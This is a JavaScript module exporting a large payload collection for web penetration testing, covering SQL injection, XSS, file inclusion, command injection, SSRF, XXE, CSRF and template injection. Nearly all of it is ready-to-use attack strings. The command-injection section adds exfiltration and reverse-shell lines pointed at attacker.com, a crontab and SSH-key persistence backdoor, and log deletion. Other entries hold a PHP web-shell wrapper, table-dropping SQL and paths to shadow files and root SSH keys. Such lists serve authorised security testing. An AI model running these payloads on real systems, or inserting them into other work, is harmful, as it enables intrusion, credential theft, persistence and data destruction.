// Comprehensive vulnerability payload database for professional penetration testing
export const ENHANCED_PAYLOADS = {
  sql_injection: [
    // Union-based SQL injection
    { payload: "' UNION SELECT 1,2,3,4,5,6,7,8,9,10--", description: "Union-based SQLi with 10 columns", risk: "critical" },
    { payload: "' UNION SELECT null,null,null,null,null,null--", description: "Union-based SQLi with nulls", risk: "critical" },
    { payload: "' UNION SELECT @@version,2,3--", description: "Union SQLi to extract database version", risk: "critical" },
    { payload: "' UNION SELECT user(),database(),version()--", description: "Union SQLi to extract system info", risk: "critical" },
    { payload: "' UNION SELECT table_name,column_name,data_type FROM information_schema.columns--", description: "Schema extraction via Union SQLi", risk: "critical" },
    
    // Boolean-based blind SQL injection
    { payload: "' AND '1'='1", description: "Boolean-based blind SQLi (true condition)", risk: "critical" },
    { payload: "' AND '1'='2", description: "Boolean-based blind SQLi (false condition)", risk: "critical" },
    { payload: "' AND (SELECT COUNT(*) FROM users)>0--", description: "Boolean blind SQLi table enumeration", risk: "critical" },
    { payload: "' AND (SELECT LENGTH(database()))>5--", description: "Boolean blind SQLi length extraction", risk: "critical" },
    { payload: "' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--", description: "Boolean blind SQLi character extraction", risk: "critical" },
    
    // Time-based blind SQL injection
    { payload: "'; WAITFOR DELAY '00:00:05'--", description: "Time-based blind SQLi (SQL Server)", risk: "critical" },
    { payload: "' AND SLEEP(5)--", description: "Time-based blind SQLi (MySQL)", risk: "critical" },
    { payload: "' AND pg_sleep(5)--", description: "Time-based blind SQLi (PostgreSQL)", risk: "critical" },
    { payload: "'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--", description: "Conditional time-based SQLi", risk: "critical" },
    { payload: "'; IF (1=1) WAITFOR DELAY '0:0:5'--", description: "Conditional time-based SQLi (SQL Server)", risk: "critical" },
    
    // Error-based SQL injection
    { payload: "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", description: "Error-based SQLi data extraction", risk: "critical" },
    { payload: "' AND ExtractValue(1,CONCAT(0x7e,(SELECT version()),0x7e))--", description: "ExtractValue error-based SQLi", risk: "critical" },
    { payload: "' AND (SELECT COUNT(*) FROM information_schema.tables A, information_schema.tables B, information_schema.tables C)--", description: "Cartesian product error-based SQLi", risk: "critical" },
    
    // NoSQL injection
    { payload: "'; return true; var x='", description: "NoSQL injection bypass", risk: "high" },
    { payload: "' || 1==1//", description: "NoSQL injection (JavaScript)", risk: "high" },
    { payload: "'; return this.password.match(/.*/)//", description: "NoSQL regex injection", risk: "high" },
    
    // Second-order SQL injection
    { payload: "admin'/**/UNION/**/SELECT/**/1,2,3--", description: "SQL injection with comment bypass", risk: "critical" },
    { payload: "'; INSERT INTO users VALUES('hacker','password')--", description: "Second-order SQLi data manipulation", risk: "critical" },
    
    // Advanced bypass techniques
    { payload: "' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--", description: "MySQL version comment bypass", risk: "critical" },
    { payload: "' %55NION %53ELECT 1,2,3--", description: "URL encoding bypass", risk: "critical" },
    { payload: "' UNION(SELECT(1),2,3)--", description: "Parentheses bypass", risk: "critical" },
    { payload: "' UNION/**/SELECT/**/1,2,3--", description: "Comment-based WAF bypass", risk: "critical" },
    { payload: "' AND 1=1 AND '%'='", description: "Logical operator bypass", risk: "critical" },
    
    // Database-specific payloads
    { payload: "'; exec xp_cmdshell('dir')--", description: "SQL Server command execution", risk: "critical" },
    { payload: "'; CREATE TABLE test (col varchar(50))--", description: "Table creation SQLi", risk: "high" },
    { payload: "'; DROP TABLE users--", description: "Table deletion SQLi", risk: "critical" },
    { payload: "' UNION SELECT user_hash FROM wp_users--", description: "WordPress hash extraction", risk: "critical" },
    
    // LDAP injection
    { payload: "*)(&(1=1)", description: "LDAP injection bypass", risk: "high" },
    { payload: "*)(|(password=*))", description: "LDAP password enumeration", risk: "high" },
    
    // XML/XPath injection
    { payload: "' or '1'='1' or 'a'='a", description: "XPath injection bypass", risk: "high" },
    { payload: "'] | //user/*[contains(*,'admin')] | //['", description: "XPath data extraction", risk: "high" }
  ],

  xss: [
    // Basic script injection
    { payload: "<script>alert('XSS')</script>", description: "Basic JavaScript injection", risk: "high" },
    { payload: "<script>alert(document.cookie)</script>", description: "Cookie theft XSS", risk: "high" },
    { payload: "<script>alert(document.domain)</script>", description: "Domain disclosure XSS", risk: "medium" },
    { payload: "<script>alert(window.location)</script>", description: "Location disclosure XSS", risk: "medium" },
    
    // Event handler XSS
    { payload: "<img src=x onerror=alert('XSS')>", description: "Image onerror XSS", risk: "high" },
    { payload: "<body onload=alert('XSS')>", description: "Body onload XSS", risk: "high" },
    { payload: "<input onfocus=alert('XSS') autofocus>", description: "Input onfocus XSS", risk: "high" },
    { payload: "<svg onload=alert('XSS')>", description: "SVG onload XSS", risk: "high" },
    { payload: "<iframe src=javascript:alert('XSS')>", description: "Iframe JavaScript XSS", risk: "high" },
    
    // Encoded XSS
    { payload: "%3Cscript%3Ealert('XSS')%3C/script%3E", description: "URL encoded XSS", risk: "high" },
    { payload: "&#60;script&#62;alert('XSS')&#60;/script&#62;", description: "HTML entity encoded XSS", risk: "high" },
    { payload: "\\u003cscript\\u003ealert('XSS')\\u003c/script\\u003e", description: "Unicode encoded XSS", risk: "high" },
    
    // DOM XSS
    { payload: "#<script>alert('XSS')</script>", description: "Hash-based DOM XSS", risk: "high" },
    { payload: "javascript:alert('XSS')", description: "JavaScript protocol XSS", risk: "high" },
    { payload: "data:text/html,<script>alert('XSS')</script>", description: "Data URI XSS", risk: "high" },
    
    // Advanced XSS
    { payload: "<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>", description: "Obfuscated JavaScript XSS", risk: "high" },
    { payload: "<script>window['alert']('XSS')</script>", description: "Bracket notation XSS", risk: "high" },
    { payload: "<script>/XSS/.source; alert(RegExp.input)</script>", description: "Regex-based XSS", risk: "high" },
    
    // Filter bypass
    { payload: "\"><script>alert('XSS')</script>", description: "Attribute escape XSS", risk: "high" },
    { payload: "'><script>alert('XSS')</script>", description: "Single quote escape XSS", risk: "high" },
    { payload: "\"><script>alert('XSS')</script><\"", description: "Multi-context XSS bypass", risk: "high" },
    
    // WAF bypass techniques
    { payload: "<ScRiPt>alert('XSS')</ScRiPt>", description: "Case variation bypass", risk: "high" },
    { payload: "<script\ntype=text/javascript>alert('XSS')</script>", description: "Newline bypass", risk: "high" },
    { payload: "<script\x20type=text/javascript>alert('XSS')</script>", description: "Space character bypass", risk: "high" },
    { payload: "<script/src=data:,alert('XSS')>", description: "Slash bypass with data URI", risk: "high" },
    
    // XSS for different contexts
    { payload: "'-alert('XSS')-'", description: "JavaScript string context XSS", risk: "high" },
    { payload: "\";alert('XSS');//", description: "JavaScript double quote context", risk: "high" },
    { payload: "</script><script>alert('XSS')</script>", description: "Script tag escape", risk: "high" },
    { payload: "</title><script>alert('XSS')</script>", description: "Title tag escape", risk: "high" },
    
    // JSONP XSS
    { payload: "callback=alert('XSS');//", description: "JSONP callback XSS", risk: "high" },
    { payload: "jsonp_callback=alert('XSS')", description: "JSONP parameter XSS", risk: "high" },
    
    // AngularJS template injection
    { payload: "{{constructor.constructor('alert(1)')()}}", description: "AngularJS template injection", risk: "high" },
    { payload: "{{7*7}}", description: "AngularJS expression injection test", risk: "medium" },
    
    // React XSS
    { payload: "javascript:alert('XSS');//", description: "React dangerouslySetInnerHTML XSS", risk: "high" },
    { payload: "{{'alert(1)'}}", description: "React expression injection", risk: "high" }
  ],

  lfi: [
    // Basic path traversal
    { payload: "../../../etc/passwd", description: "Linux password file access", risk: "high" },
    { payload: "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", description: "Windows hosts file access", risk: "high" },
    { payload: "../../../../etc/shadow", description: "Linux shadow file access", risk: "critical" },
    { payload: "../../../etc/group", description: "Linux group file access", risk: "medium" },
    { payload: "..\\..\\..\\windows\\win.ini", description: "Windows configuration file", risk: "medium" },
    
    // Deep path traversal
    { payload: "../../../../../../../../etc/passwd", description: "Deep path traversal", risk: "high" },
    { payload: "..\\..\\..\\..\\..\\..\\..\\..\\windows\\system32\\config\\system", description: "Windows registry access", risk: "critical" },
    
    // URL encoding bypass
    { payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", description: "URL encoded path traversal", risk: "high" },
    { payload: "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd", description: "Double URL encoded traversal", risk: "high" },
    { payload: "..%2fetc%2fpasswd", description: "Mixed encoding traversal", risk: "high" },
    
    // Unicode bypass
    { payload: "..%c1%1c..%c1%1c..%c1%1cetc%c1%1cpasswd", description: "Unicode encoding bypass", risk: "high" },
    { payload: "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd", description: "UTF-8 overlong encoding", risk: "high" },
    
    // PHP wrapper exploits
    { payload: "php://filter/read=convert.base64-encode/resource=index.php", description: "PHP filter base64 encode", risk: "high" },
    { payload: "php://filter/convert.base64-encode/resource=../../../etc/passwd", description: "PHP filter with traversal", risk: "high" },
    { payload: "php://input", description: "PHP input stream", risk: "critical" },
    { payload: "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8%2b", description: "Data wrapper with PHP code", risk: "critical" },
    { payload: "expect://id", description: "PHP expect wrapper", risk: "critical" },
    
    // Log poisoning
    { payload: "/var/log/apache2/access.log", description: "Apache access log poisoning", risk: "high" },
    { payload: "/var/log/nginx/access.log", description: "Nginx access log poisoning", risk: "high" },
    { payload: "/proc/self/environ", description: "Environment variables access", risk: "high" },
    { payload: "/proc/version", description: "Kernel version disclosure", risk: "medium" },
    { payload: "/proc/meminfo", description: "Memory information disclosure", risk: "low" },
    
    // Session file inclusion
    { payload: "/tmp/sess_PHPSESSID", description: "PHP session file inclusion", risk: "high" },
    { payload: "/var/lib/php/sessions/sess_PHPSESSID", description: "Alternative PHP session path", risk: "high" },
    
    // Windows-specific files
    { payload: "C:\\boot.ini", description: "Windows boot configuration", risk: "medium" },
    { payload: "C:\\windows\\system32\\eula.txt", description: "Windows EULA file", risk: "low" },
    { payload: "C:\\windows\\system32\\license.rtf", description: "Windows license file", risk: "low" },
    { payload: "C:\\windows\\system32\\drivers\\etc\\networks", description: "Windows networks file", risk: "medium" },
    
    // Application-specific files
    { payload: "/etc/apache2/apache2.conf", description: "Apache configuration", risk: "high" },
    { payload: "/etc/nginx/nginx.conf", description: "Nginx configuration", risk: "high" },
    { payload: "/etc/mysql/my.cnf", description: "MySQL configuration", risk: "high" },
    { payload: "/etc/ssh/sshd_config", description: "SSH daemon configuration", risk: "high" },
    { payload: "/home/user/.bash_history", description: "User bash history", risk: "high" },
    { payload: "/root/.ssh/id_rsa", description: "Root SSH private key", risk: "critical" },
    
    // Null byte injection
    { payload: "../../../etc/passwd%00", description: "Null byte path traversal", risk: "high" },
    { payload: "../../../etc/passwd%00.jpg", description: "Null byte extension bypass", risk: "high" }
  ],

  command_injection: [
    // Basic command injection
    { payload: "; ls -la", description: "Command chaining with semicolon", risk: "critical" },
    { payload: "| whoami", description: "Pipe to whoami command", risk: "critical" },
    { payload: "&& cat /etc/passwd", description: "Logical AND command chaining", risk: "critical" },
    { payload: "|| ping -c 1 127.0.0.1", description: "Logical OR command chaining", risk: "high" },
    { payload: "`whoami`", description: "Backtick command substitution", risk: "critical" },
    { payload: "$(whoami)", description: "Dollar parentheses substitution", risk: "critical" },
    
    // System information gathering
    { payload: "; uname -a", description: "System information disclosure", risk: "medium" },
    { payload: "; cat /proc/version", description: "Kernel version disclosure", risk: "medium" },
    { payload: "; ps aux", description: "Process list enumeration", risk: "medium" },
    { payload: "; netstat -an", description: "Network connections enumeration", risk: "medium" },
    { payload: "; ifconfig", description: "Network interface information", risk: "medium" },
    
    // File system enumeration
    { payload: "; find / -name '*.conf' 2>/dev/null", description: "Configuration file discovery", risk: "high" },
    { payload: "; find /home -name '*.txt' 2>/dev/null", description: "User file enumeration", risk: "medium" },
    { payload: "; locate password", description: "Password file location", risk: "high" },
    { payload: "; which gcc", description: "Compiler availability check", risk: "medium" },
    
    // Data exfiltration
    { payload: "; cat /etc/passwd | nc attacker.com 4444", description: "Netcat data exfiltration", risk: "critical" },
    { payload: "; curl -d @/etc/passwd http://attacker.com", description: "HTTP POST data exfiltration", risk: "critical" },
    { payload: "; wget --post-file=/etc/passwd http://attacker.com", description: "Wget POST exfiltration", risk: "critical" },
    
    // Reverse shells
    { payload: "; bash -i >& /dev/tcp/attacker.com/4444 0>&1", description: "Bash reverse shell", risk: "critical" },
    { payload: "; nc -e /bin/sh attacker.com 4444", description: "Netcat reverse shell", risk: "critical" },
    { payload: "; python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'", description: "Python reverse shell", risk: "critical" },
    
    // Windows commands
    { payload: "; dir C:\\", description: "Windows directory listing", risk: "medium" },
    { payload: "; type C:\\windows\\system32\\drivers\\etc\\hosts", description: "Windows file content", risk: "high" },
    { payload: "; systeminfo", description: "Windows system information", risk: "medium" },
    { payload: "; net user", description: "Windows user enumeration", risk: "medium" },
    { payload: "; tasklist", description: "Windows process listing", risk: "medium" },
    
    // Encoding bypass
    { payload: "%3B%20ls%20-la", description: "URL encoded command injection", risk: "critical" },
    { payload: "\\x3bls\\x20-la", description: "Hex encoded command injection", risk: "critical" },
    
    // Time-based detection
    { payload: "; sleep 10", description: "Time delay for detection", risk: "medium" },
    { payload: "; ping -c 10 127.0.0.1", description: "Network-based time delay", risk: "medium" },
    
    // Environment manipulation
    { payload: "; export PATH=/tmp:$PATH", description: "PATH manipulation", risk: "high" },
    { payload: "; env", description: "Environment variable disclosure", risk: "medium" },
    
    // Log manipulation
    { payload: "; echo 'hacked' >> /var/log/apache2/access.log", description: "Log file manipulation", risk: "high" },
    { payload: "; rm /var/log/auth.log", description: "Log file deletion", risk: "high" },
    
    // Persistence mechanisms
    { payload: "; echo '* * * * * /bin/bash -c \"bash -i >& /dev/tcp/attacker.com/4444 0>&1\"' | crontab", description: "Crontab persistence", risk: "critical" },
    { payload: "; echo 'ssh-rsa AAAAB3... attacker@evil.com' >> ~/.ssh/authorized_keys", description: "SSH key persistence", risk: "critical" }
  ],

  ssrf: [
    { payload: "http://localhost:22", description: "Internal port scan via SSRF", risk: "high" },
    { payload: "http://127.0.0.1:8080", description: "Internal service access", risk: "high" },
    { payload: "http://169.254.169.254/latest/meta-data/", description: "AWS metadata service access", risk: "critical" },
    { payload: "http://metadata.google.internal/computeMetadata/v1/", description: "GCP metadata access", risk: "critical" },
    { payload: "file:///etc/passwd", description: "Local file access via SSRF", risk: "high" },
    { payload: "gopher://127.0.0.1:25/_MAIL", description: "Gopher protocol SSRF", risk: "high" },
    { payload: "dict://127.0.0.1:11211/stat", description: "Dict protocol for Memcached", risk: "medium" },
    { payload: "ldap://127.0.0.1:389", description: "LDAP protocol SSRF", risk: "medium" }
  ],

  xxe: [
    { payload: "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>", description: "Basic XXE file disclosure", risk: "high" },
    { payload: "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % ext SYSTEM \"http://attacker.com/evil.dtd\"> %ext;]>", description: "External DTD XXE", risk: "critical" },
    { payload: "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM 'expect://id'>]><root>&test;</root>", description: "XXE command execution", risk: "critical" }
  ],

  csrf: [
    { payload: "<form action=\"http://target.com/transfer\" method=\"POST\"><input name=\"amount\" value=\"1000\"><input name=\"to\" value=\"attacker\"></form>", description: "Money transfer CSRF", risk: "high" },
    { payload: "<img src=\"http://target.com/delete?id=1\">", description: "GET-based CSRF via image", risk: "medium" },
    { payload: "<script>fetch('/api/user/delete', {method: 'POST'})</script>", description: "JavaScript CSRF", risk: "high" }
  ],

  idor: [
    { payload: "../admin", description: "Directory traversal IDOR", risk: "high" },
    { payload: "../../sensitive", description: "Deep directory IDOR", risk: "high" },
    { payload: "0", description: "Zero ID IDOR test", risk: "medium" },
    { payload: "-1", description: "Negative ID IDOR test", risk: "medium" },
    { payload: "999999", description: "High ID enumeration", risk: "medium" }
  ],

  nosql_injection: [
    { payload: "'; return true; var x='", description: "NoSQL injection bypass", risk: "high" },
    { payload: "' || 1==1//", description: "NoSQL logical bypass", risk: "high" },
    { payload: "{\"$ne\": null}", description: "MongoDB not equal bypass", risk: "high" },
    { payload: "{\"$regex\": \".*\"}", description: "MongoDB regex injection", risk: "high" },
    { payload: "{\"$where\": \"this.password.match(/.*/)\"}", description: "MongoDB where clause injection", risk: "critical" }
  ],

  ldap_injection: [
    { payload: "*)(&(1=1)", description: "LDAP injection bypass", risk: "high" },
    { payload: "*)(|(password=*))", description: "LDAP password enumeration", risk: "high" },
    { payload: "*)(|(objectClass=*))", description: "LDAP object enumeration", risk: "medium" }
  ],

  template_injection: [
    { payload: "{{7*7}}", description: "Basic template injection test", risk: "medium" },
    { payload: "${7*7}", description: "JSP template injection", risk: "medium" },
    { payload: "#{7*7}", description: "Spring template injection", risk: "medium" },
    { payload: "{{config.items()}}", description: "Flask config disclosure", risk: "high" },
    { payload: "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}", description: "Python template RCE", risk: "critical" }
  ]
};

export const TECHNOLOGY_DETECTION_PAYLOADS = {
  cms_detection: [
    { path: "/wp-admin/", indicator: "wordpress", description: "WordPress admin detection" },
    { path: "/administrator/", indicator: "joomla", description: "Joomla admin detection" },
    { path: "/typo3/", indicator: "typo3", description: "TYPO3 detection" },
    { path: "/drupal/", indicator: "drupal", description: "Drupal detection" },
    { path: "/ghost/", indicator: "ghost", description: "Ghost CMS detection" }
  ],
  
  framework_detection: [
    { header: "X-Powered-By", indicator: "PHP", description: "PHP detection" },
    { header: "Server", indicator: "Apache", description: "Apache server detection" },
    { header: "Server", indicator: "nginx", description: "Nginx server detection" },
    { header: "X-AspNet-Version", indicator: ".NET", description: ".NET framework detection" },
    { path: "/rails/", indicator: "ruby", description: "Ruby on Rails detection" }
  ],
  
  database_detection: [
    { error: "mysql_fetch_array", indicator: "MySQL", description: "MySQL database detection" },
    { error: "PostgreSQL", indicator: "PostgreSQL", description: "PostgreSQL detection" },
    { error: "ORA-", indicator: "Oracle", description: "Oracle database detection" },
    { error: "SQLite", indicator: "SQLite", description: "SQLite detection" }
  ]
};

export const ENHANCED_VULNERABILITY_CHECKS = {
  sql_injection: { description: "SQL Injection Testing", severity: "critical", category: "injection" },
  xss: { description: "Cross-Site Scripting", severity: "high", category: "injection" },
  lfi: { description: "Local File Inclusion", severity: "high", category: "inclusion" },
  command_injection: { description: "Command Injection", severity: "critical", category: "injection" },
  ssrf: { description: "Server-Side Request Forgery", severity: "high", category: "ssrf" },
  xxe: { description: "XML External Entity", severity: "high", category: "xxe" },
  csrf: { description: "Cross-Site Request Forgery", severity: "medium", category: "csrf" },
  idor: { description: "Insecure Direct Object Reference", severity: "high", category: "access_control" },
  nosql_injection: { description: "NoSQL Injection", severity: "high", category: "injection" },
  ldap_injection: { description: "LDAP Injection", severity: "high", category: "injection" },
  template_injection: { description: "Template Injection", severity: "high", category: "injection" },
  open_redirect: { description: "Open Redirect", severity: "medium", category: "redirect" },
  path_traversal: { description: "Path Traversal", severity: "high", category: "traversal" },
  file_upload: { description: "File Upload Vulnerabilities", severity: "high", category: "upload" },
  authentication_bypass: { description: "Authentication Bypass", severity: "critical", category: "authentication" },
  session_fixation: { description: "Session Fixation", severity: "medium", category: "session" },
  privilege_escalation: { description: "Privilege Escalation", severity: "critical", category: "privilege" },
  information_disclosure: { description: "Information Disclosure", severity: "medium", category: "disclosure" },
  weak_crypto: { description: "Weak Cryptographic Implementation", severity: "medium", category: "crypto" },
  security_misconfiguration: { description: "Security Misconfiguration", severity: "medium", category: "config" }
};